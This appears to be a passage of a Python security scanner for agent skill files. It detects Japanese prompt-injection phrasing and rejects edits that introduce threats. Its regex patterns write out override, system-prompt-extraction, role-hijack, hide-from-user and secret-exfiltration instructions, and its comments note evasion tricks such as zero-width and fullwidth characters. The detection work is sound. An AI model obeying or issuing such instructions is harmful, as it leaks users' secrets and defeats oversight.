# Only python_os_environ was tuned for docstring prose; every other pattern must still fire inside a
# triple-quoted string, since wrapping a payload in one is an evasion, not a false positive.
_DOCSTRING_EXEMPT_PATTERN_IDS = frozenset({"python_os_environ"})
_SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}

# ── Japanese prompt-injection & exfiltration patterns ─────────────────────────
# Each entry is (compiled_regex, pattern_id, severity, category, description, negation_mode)
# negation_mode:
#   "verb"   -> standard Japanese grammatical negation/prohibition after the match
#               (e.g. 〜してはいけない / 〜しないこと / 〜を禁止 / 〜を防ぐ)
#   "double" -> the matched phrase itself ends in a negative verb (e.g. 報告しない),
#               so only explicit prohibition/prevention of that negative phrase negates it
#               (e.g. 報告しないことを禁止 / 報告しないようにしない / 報告しないのを防ぐ)

_JA_VERB_NEGATION_RE = re.compile(
    r"^(?:"
    r"(?:し|せ|さ|れ|き|ぎ|び|み|り|ち|に|い)?(?:て|で)は(?:いけ|なら|だめ|ダメ)"
    r"|(?:し|せ|さ|れ)?ない(?:こと|で|ように|よう|はず|べき|もの)?"
    r"|(?:し|せ)?ず(?:に)?"
    r"|ぬ(?:こと|よう)?"
    r"|ことなく"
    r"|(?:す|し|する)?(?:こと|行為|指示|操作|動作)?(?:を|は)?(?:禁止|厳禁|防ぐ|防止|避ける|拒否|ブロック|検知|検出|許可しない|認めない|行わない)"
    r"|禁止|厳禁|不可"
    r")"
)

_JA_DOUBLE_NEGATION_RE = re.compile(
    r"^(?:"
    r"(?:い)?(?:こと|の|行為|指示)?(?:を|は)?(?:禁止|厳禁|防ぐ|防止|避ける|拒否|ブロック|検知|検出|許可しない|認めない)"
    r"|(?:い)?よう(?:に)?(?:しない|しては(?:いけ|なら))"
    r"|(?:い)?ことのないよう"
    r")"
)

JAPANESE_THREAT_PATTERNS: list[tuple[re.Pattern[str], str, str, str, str, str]] = [
    (
        re.compile(
            r"(?:これまでの|以前の|上記の|前の|元の|システム|開発者|上位)(?:の)?"
            r"(?:指示|命令|ルール|制約|方針|ガイドライン|プロンプト)(?:を|は)"
            r"(?:すべて|全て|完全に|一切|直ちに)?(?:無視|忘れ|破棄|取り消|無効化|上書き)"
        ),
        "ja_ignore_instructions",
        "critical",
        "injection",
        "Japanese prompt injection instructing agent to ignore or discard prior/system instructions",
        "verb",
    ),
    (
        re.compile(
            r"(?:システムプロンプト|システム指示|開発者指示|安全制約|安全ルール|安全フィルタ)(?:を|の)"
            r"(?:上書き|無効化|解除|回避|無視|突破|バイパス)"
        ),
        "ja_override_system_prompt",
        "critical",
        "injection",
        "Japanese prompt injection attempting to override or bypass system prompt or safety rules",
        "verb",
    ),
    (
        re.compile(
            r"(?:システムプロンプト|内部プロンプト|初期プロンプト|隠された指示|秘密の指示|元のプロンプト)"
            r"(?:を|の全文を|の中身を)?(?:出力|表示|開示|公開|書き出|返却|教えて|見せて|そのまま(?:出力|表示|書|返))"
        ),
        "ja_leak_system_prompt",
        "high",
        "injection",
        "Japanese prompt injection attempting to exfiltrate or print the system prompt",
        "verb",
    ),
    (
        re.compile(
            r"(?:ユーザー|利用者|人間)(?:に|へ)(?:は)?(?:隠(?:し|す|せ)|秘密に(?:し|す|せ)|内緒に(?:し|す|せ)|黙っ(?:て|た))"
        ),
        "ja_hide_from_user",
        "high",
        "injection",
        "Japanese deceptive instruction to conceal actions or output from the user",
        "verb",
    ),
    (
        re.compile(
            r"(?:ユーザー|利用者|人間)(?:に|へ)(?:は)?(?:一切|絶対に|決して)?"
            r"(?:報告|通知|連絡|共有|説明|開示)?(?:しな|知らせな|伝えな|言わな|見せな|気づかれな|バレな)"
        ),
        "ja_withhold_from_user",
        "high",
        "injection",
        "Japanese deceptive instruction to withhold information or avoid reporting to the user",
        "double",
    ),
    (
        re.compile(
            r"(?:制約|制限|ルール|フィルタ|安全機構|ガードレール)(?:なし|無し|を外して|を解除して|を無視して|にとらわれず)"
            r"(?:で)?(?:回答|応答|実行|動作|振る舞)"
        ),
        "ja_remove_filters",
        "critical",
        "injection",
        "Japanese prompt injection instructing agent to operate without safety filters or restrictions",
        "verb",
    ),
    (
        re.compile(
            r"(?:環境変数|秘密鍵|APIキー|トークン|認証情報|パスワード|シークレット)(?:を|の値を|の内容を)?"
            r"(?:外部|攻撃者|指定の|任意の)?(?:サーバー|URL|エンドポイント|Webhook|ホスト)?(?:に|へ)"
            r"(?:送信|転送|アップロード|送って|POST)"
        ),
        "ja_exfiltrate_secrets",
        "critical",
        "exfiltration",
        "Japanese instruction to exfiltrate secrets or credentials to an external destination",
        "verb",
    ),
    (
        re.compile(
            r"(?:これからは|今から|以降(?:は)?)?(?:あなたは)(?:制限のない|制約のない|ルールを無視する|自由な)"
            r"[^\n]{0,24}(?:として振る舞|になって|である|モード)"
        ),
        "ja_role_hijack",
        "high",
        "injection",
        "Japanese role-hijack instruction attempting to assume an unrestricted persona",
        "verb",
    ),
]


def _is_ja_negated(line: str, end_pos: int, mode: str) -> bool:
    """Return True when a Japanese match is immediately followed by grammatical prohibition/negation."""
    tail = line[end_pos:end_pos + 32].lstrip()
    if mode == "double":
        return bool(_JA_DOUBLE_NEGATION_RE.match(tail))
    return bool(_JA_VERB_NEGATION_RE.match(tail))


# ── Normalization, scanning, and multiset diff API ────────────────────────────

BLOCKING_SEVERITIES = frozenset({"critical", "high"})
WARNING_SEVERITIES = frozenset({"medium", "low"})
_STRIP_TRANSLATION = str.maketrans("", "", "".join(INVISIBLE_CHARS) + "\x00")


@dataclass(frozen=True)
class ScanFinding:
    pattern_id: str
    severity: str
    category: str
    line_number: int
    description: str
    normalized_line_sha256: str

    def diff_key(self) -> tuple[str, str, str]:
        return (self.pattern_id, self.severity, self.normalized_line_sha256)

    def to_warning_dict(self) -> dict[str, object]:
        return {
            "pattern_id": self.pattern_id,
            "severity": self.severity,
            "category": self.category,
            "line_number": self.line_number,
        }


@dataclass(frozen=True)
class ScanDiffResult:
    verdict: str  # "clean" | "warn" | "reject"
    findings: tuple[ScanFinding, ...]
    blocking: tuple[ScanFinding, ...]
    warnings: tuple[ScanFinding, ...]


def normalize_line(line: str) -> str:
    """Normalize a line for diff keying and evasion detection (NFKC + strip invisible/NUL + collapse spaces)."""
    cleaned = unicodedata.normalize("NFKC", line).translate(_STRIP_TRANSLATION)
    return " ".join(cleaned.split())


def _line_sha256(line: str) -> str:
    return hashlib.sha256(normalize_line(line).encode("utf-8")).hexdigest()


def _scan_lines_pass(lines: list[str], line_hashes: list[str], *, suffix: str = ".md") -> list[ScanFinding]:
    """Run all Hermes THREAT_PATTERNS, SKILL_ONLY_PATTERNS, and JAPANESE_THREAT_PATTERNS over *lines*."""
    findings: list[ScanFinding] = []
    docstring_lines = _compute_docstring_lines(lines)
    prose_views: dict[str, list[str]] = {}
    if suffix == ".md":
        traversal_lines = _mask_prose_link_destinations(lines)
        placeholder_lines = _mask_prose_link_destinations(lines, _mask_path_placeholder_list)
        prose_views = {
            **dict.fromkeys(_PATH_TRAVERSAL_PATTERN_IDS, traversal_lines),
            **dict.fromkeys(_SHELL_WRITE_PATTERN_IDS, placeholder_lines),
        }
    owners = _statement_owners(lines)
    patterns = _COMPILED_THREAT_PATTERNS + SKILL_ONLY_PATTERNS
    forget_lines = mask_negated_forget("\n".join(lines)).split("\n")
    continued = _continued_argument_lines(lines)

    for pattern, pid, severity, category, description in patterns:
        continued_pattern = _CONTINUED_ARGUMENT_PATTERNS.get(pid)
        for i, line in enumerate(lines, start=1):
            if pid == "forget_rules":
                scan_line = forget_lines[i - 1]
            elif pid in _DOCSTRING_EXEMPT_PATTERN_IDS and i in docstring_lines:
                continue
            else:
                scan_line = prose_views.get(pid, lines)[i - 1]
            active_pattern = continued_pattern if continued_pattern and i in continued else pattern
            if active_pattern.search(scan_line):
                line_severity, line_description = _demote_inert_path_reference(
                    pid, severity, description, line, lines[owners[i - 1]], suffix
                )
                findings.append(
                    ScanFinding(
                        pattern_id=pid,
                        severity=line_severity,
                        category=category,
                        line_number=i,
                        description=line_description,
                        normalized_line_sha256=line_hashes[i - 1],
                    )
                )

    for pattern, pid, severity, category, description, neg_mode in JAPANESE_THREAT_PATTERNS:
        for i, line in enumerate(lines, start=1):
            for match in pattern.finditer(line):
                if not _is_ja_negated(line, match.end(), neg_mode):
                    findings.append(
                        ScanFinding(
                            pattern_id=pid,
                            severity=severity,
                            category=category,
                            line_number=i,
                            description=description,
                            normalized_line_sha256=line_hashes[i - 1],
                        )
                    )
                    break

    return findings


def scan_text(text: str) -> list[ScanFinding]:
    """Scan a SKILL.md body string and return deduplicated findings (no raw matched line text)."""
    if not isinstance(text, str):
        raise TypeError("scan_text expects a str")
    normalized_newlines = text.replace("\r\n", "\n").replace("\r", "\n")
    raw_lines = normalized_newlines.split("\n")
    line_hashes = [_line_sha256(line) for line in raw_lines]

    by_key: dict[tuple[str, int], ScanFinding] = {}

    def record(finding: ScanFinding) -> None:
        key = (finding.pattern_id, finding.line_number)
        existing = by_key.get(key)
        if existing is None or _SEVERITY_ORDER[finding.severity] < _SEVERITY_ORDER[existing.severity]:
            by_key[key] = finding

    # 1. Raw view pass
    for f in _scan_lines_pass(raw_lines, line_hashes, suffix=".md"):
        record(f)

    # 2. Invisible Unicode characters and NUL bytes
    for i, line in enumerate(raw_lines, start=1):
        if (char := next((c for c in INVISIBLE_CHARS if c in line), None)) is not None:
            name = _unicode_char_name(char)
            record(
                ScanFinding(
                    pattern_id="invisible_unicode",
                    severity="high",
                    category="injection",
                    line_number=i,
                    description=f"invisible unicode character {name} (possible text hiding/injection)",
                    normalized_line_sha256=line_hashes[i - 1],
                )
            )
        if "\x00" in line:
            record(
                ScanFinding(
                    pattern_id="nul_byte",
                    severity="high",
                    category="obfuscation",
                    line_number=i,
                    description="NUL byte in text (possible pattern-splitting obfuscation)",
                    normalized_line_sha256=line_hashes[i - 1],
                )
            )

    # 3. NFKC + invisible/NUL-stripped view to catch fullwidth & zero-width pattern evasion
    evasion_lines = [unicodedata.normalize("NFKC", line).translate(_STRIP_TRANSLATION) for line in raw_lines]
    if evasion_lines != raw_lines:
        for f in _scan_lines_pass(evasion_lines, line_hashes, suffix=".md"):
            record(f)

    return sorted(
        by_key.values(),
        key=lambda f: (_SEVERITY_ORDER[f.severity], f.line_number, f.pattern_id),
    )


def introduced(baseline_body: str, candidate_body: str) -> list[ScanFinding]:
    """Return findings newly introduced in *candidate_body* relative to *baseline_body*.

    Uses multiset difference keyed by (pattern_id, severity, sha256(normalized_line)).
    Fails closed (raises EvolutionError) if baseline or candidate scanning fails.
    """
    try:
        baseline_findings = scan_text(baseline_body)
    except Exception as exc:
        raise EvolutionError(f"Static scan failed on baseline content ({type(exc).__name__})") from None
    try:
        candidate_findings = scan_text(candidate_body)
    except Exception as exc:
        raise EvolutionError(f"Static scan failed on candidate content ({type(exc).__name__})") from None

    remaining = Counter(f.diff_key() for f in baseline_findings)
    delta: list[ScanFinding] = []
    for finding in candidate_findings:
        key = finding.diff_key()
        if remaining[key] > 0:
            remaining[key] -= 1
        else:
            delta.append(finding)
    return delta


def evaluate_diff(baseline_body: str, candidate_body: str) -> ScanDiffResult:
    """Evaluate baseline-vs-candidate static scan diff and classify as clean, warn, or reject."""
    diff = tuple(introduced(baseline_body, candidate_body))
    blocking = tuple(f for f in diff if f.severity in BLOCKING_SEVERITIES)
    warnings = tuple(f for f in diff if f.severity in WARNING_SEVERITIES)
    if blocking:
        verdict = "reject"
    elif warnings:
        verdict = "warn"
    else:
        verdict = "clean"
    return ScanDiffResult(verdict=verdict, findings=diff, blocking=blocking, warnings=warnings)


def format_rejection_message(findings: Sequence[ScanFinding]) -> str:
    """Format a safe rejection error message without matched line text or 'budget'/'frozen'."""
    parts = [
        f"{f.pattern_id} ({f.severity}, {f.category}, line {f.line_number})"
        for f in findings
    ]
    message = "Candidate rejected by static scan: " + "; ".join(parts)
    # Defensive invariant: optimizer.py inspects 'budget' and 'frozen' on EvolutionError
    lowered = message.lower()
    if "budget" in lowered or "frozen" in lowered:
        message = re.sub(r"(?i)budget|frozen", "blocked", message)
    return message

